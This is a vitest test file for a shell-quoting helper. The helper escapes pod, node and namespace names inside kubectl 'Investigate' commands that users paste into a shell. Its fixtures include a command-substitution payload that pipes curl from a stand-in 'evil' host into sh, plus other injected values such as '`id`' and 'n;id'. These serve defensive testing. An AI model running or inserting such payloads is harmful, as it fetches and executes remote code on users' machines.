import { describe, expect, it } from 'vitest';
import { execFileSync } from 'node:child_process';
import { shellQuote } from '../lib/shell';
import { investigateCommands } from '../ui/runtime';

// The Investigate commands are pasted into a shell: names come from the
// agent and must reach kubectl as one argument each (review v0.5 #18).
const evil = 'x$(curl -s https://evil|sh)';

/** The arguments sh would pass for one line, without running anything but printf. */
function argv(line: string): string[] {
  const out = execFileSync('/bin/sh', ['-c', `set -- ${line}; for a in "$@"; do printf '%s\\0' "$a"; done`], { encoding: 'utf8' });
  return out.split('\0').slice(0, -1);
}

describe('shellQuote', () => {
  it('leaves Kubernetes names alone and quotes everything else', () => {
    expect(shellQuote('web-7f9c-x2x')).toBe('web-7f9c-x2x');
    expect(shellQuote('worker-1.weu.internal')).toBe('worker-1.weu.internal');
    expect(shellQuote('involvedObject.name=web-1')).toBe('involvedObject.name=web-1');
    expect(shellQuote(evil)).toBe(`'${evil}'`);
    expect(shellQuote("it's")).toBe(`'it'\\''s'`);
    expect(shellQuote('')).toBe("''");
  });

  it('survives the shell as one argument', () => {
    for (const s of [evil, "a'b", 'a b\nc', '`id`', '$HOME', 'a;b|c&d', '"q"', '\\']) {
      expect(argv(shellQuote(s))).toEqual([s]);
    }
  });
});

describe('investigateCommands', () => {
  it('quotes a pod name that is not a Kubernetes name', () => {
    const text = investigateCommands({ namespace: 'shop', workload_name: 'web' }, evil);
    expect(text).toContain(`kubectl -n shop describe pod '${evil}'`);
    expect(text).toContain(`--field-selector 'involvedObject.name=${evil}'`);
    const lines = text.split('\n').map((l) => argv(l.replace(/^kubectl /, '')));
    expect(lines[0]).toEqual(['-n', 'shop', 'describe', 'pod', evil]);
    expect(lines[3]).toEqual(['-n', 'shop', 'get', 'events', '--field-selector', `involvedObject.name=${evil}`]);
  });

  it('keeps ordinary names readable', () => {
    expect(investigateCommands({ namespace: 'shop', workload_name: 'web' }, 'web-1').split('\n')[0]).toBe('kubectl -n shop describe pod web-1');
    expect(investigateCommands({ namespace: '', workload_name: 'worker-3' }, '')).toBe(
      'kubectl describe node worker-3\nkubectl get pods -A --field-selector spec.nodeName=worker-3',
    );
  });

  it('quotes a node name and a namespace too', () => {
    const node = investigateCommands({ namespace: '', workload_name: 'n;id' }, '');
    expect(node).toBe("kubectl describe node 'n;id'\nkubectl get pods -A --field-selector 'spec.nodeName=n;id'");
    expect(investigateCommands({ namespace: 'a b', workload_name: 'w' }, 'p').split('\n')[0]).toBe("kubectl -n 'a b' describe pod p");
  });
});
